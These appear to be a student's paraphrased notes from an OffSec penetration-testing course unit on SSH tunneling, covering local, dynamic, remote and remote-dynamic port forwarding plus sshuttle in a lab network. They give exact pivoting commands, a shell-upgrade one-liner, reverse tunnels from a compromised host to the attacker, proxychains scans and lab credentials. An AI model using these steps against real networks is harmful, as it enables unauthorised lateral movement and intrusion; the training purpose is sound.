# Module 19.3 SSH tunneling — source capture (OffSec portal, paraphrased)

URLs (portal): Port Redirection and SSH Tunneling → SSH tunneling learning unit (19.3.1–19.3.5).

== 19.3 intro ==
Objectives: SSH tunneling fundamentals; local/dynamic/remote/remote-dynamic port forwarding; pros/cons of sshuttle.
Tunneling = encapsulate one data stream inside another. SSH is a tunneling protocol: shell, passwords, and almost any data ride an encrypted tunnel. Blends into normal admin traffic (OpenSSH common on Linux; increasingly on Windows). Official docs call this SSH port forwarding. Four OpenSSH forwarding types + sshuttle covered.

== 19.3.1 SSH local port forwarding (-L) ==
Contrast with Socat: Socat listens AND forwards on the same host. Local SSH forward: SSH client listens; packets tunnel to SSH server; server forwards to a specified socket.
Scenario: Socat gone on CONFLUENCE01; still have cracked creds; no firewall on CONFLUENCE01 binds; SSH CONFLUENCE01→PGDATABASE01 as database_admin; deeper subnet has HRSHARES 172.16.50.217 SMB:445.
Prep TTY: `python3 -c 'import pty; pty.spawn("/bin/sh")'` then `ssh database_admin@10.4.50.215`. Enumerate ens224 172.16.50.215; find HRSHARES.
Forward (on CONFLUENCE01): `ssh -N -L 0.0.0.0:4455:172.16.50.217:445 database_admin@10.4.50.215`
- `-N` = no shell, tunnel only
- `-L [bind:]port:host:hostport` = listen locally, forward via server
Verify: `ss -ntplu` shows 0.0.0.0:4455.
From Kali: `smbclient -p 4455 -L //192.168.50.63/ -U hr_admin --password=Welcome1234` then scripts share. One-to-one: one listen port → one target socket.

== 19.3.2 SSH dynamic port forwarding (-D) ==
`-D` opens a SOCKS proxy on the client side → many hosts/ports through one tunnel.
On CONFLUENCE01: `ssh -N -D 0.0.0.0:9999 database_admin@10.4.50.215`
Tools without native SOCKS need Proxychains. Edit `/etc/proxychains4.conf` last line: `socks5 192.168.50.63 9999` (socks4 also works; socks5 adds auth/IPv6/UDP/DNS).
`proxychains smbclient -L //172.16.50.217/ -U hr_admin --password=Welcome1234`
`sudo proxychains nmap -vvv -sT --top-ports=20 -Pn 172.16.50.217` — use `-sT` because SOCKS cannot carry raw scans.

== 19.3.3 SSH remote port forwarding (-R) ==
Direction flips: compromised host SSHes back to attacker (Kali must run sshd). Bind a port on Kali; traffic through tunnel is forwarded by the remote client side to a target that host can reach.
Use when inbound to the pivot is blocked but outbound to attacker is allowed.
Kali: `sudo systemctl start ssh` (or equivalent).
From pivot: `ssh -N -R 127.0.0.1:2345:10.4.50.215:5432 kali@192.168.118.4`
From Kali: `psql -h 127.0.0.1 -p 2345 -U postgres`.

== 19.3.4 SSH remote dynamic port forwarding ==
`-R` with only a port → SOCKS proxy bound on the SSH server side (Kali). Combines remote + dynamic.
From pivot: `ssh -N -R 9998 kali@192.168.118.4`
Kali proxychains: `socks5 127.0.0.1 9998` then proxychains tools (e.g. nmap via SOCKS against further hosts).

== 19.3.5 Using sshuttle ==
VPN-like over SSH: installs local routes so whole subnets go through the tunnel transparently (no proxychains). Needs root on the SSH client (Kali) and Python3 on the SSH server.
Lab: on CONFLUENCE01 `socat TCP-LISTEN:2222,fork TCP:10.4.50.215:22` then Kali `sshuttle -r database_admin@192.168.50.63:2222 10.4.50.0/24 172.16.50.0/24` then `smbclient -L //172.16.50.217/ -U hr_admin --password=Welcome1234` without wrapping.
